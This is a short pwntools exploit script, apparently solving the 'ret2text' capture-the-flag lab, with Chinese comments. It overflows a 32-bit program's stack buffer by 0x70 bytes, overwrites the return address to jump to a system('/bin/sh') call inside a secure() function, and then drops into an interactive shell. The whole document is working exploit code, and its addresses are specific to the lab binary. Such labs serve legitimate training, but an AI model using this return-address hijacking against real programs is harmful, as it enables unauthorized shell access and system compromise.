from pwn import *

context.arch = 'i386'

# buf 到 main 返回地址的偏移
offset = 0x70

# secure() 中准备 system("/bin/sh") 的位置
target = 0x804863a

p = process('./ret2text')
payload = b'A' * offset + p32(target)
p.sendline(payload)
p.interactive()
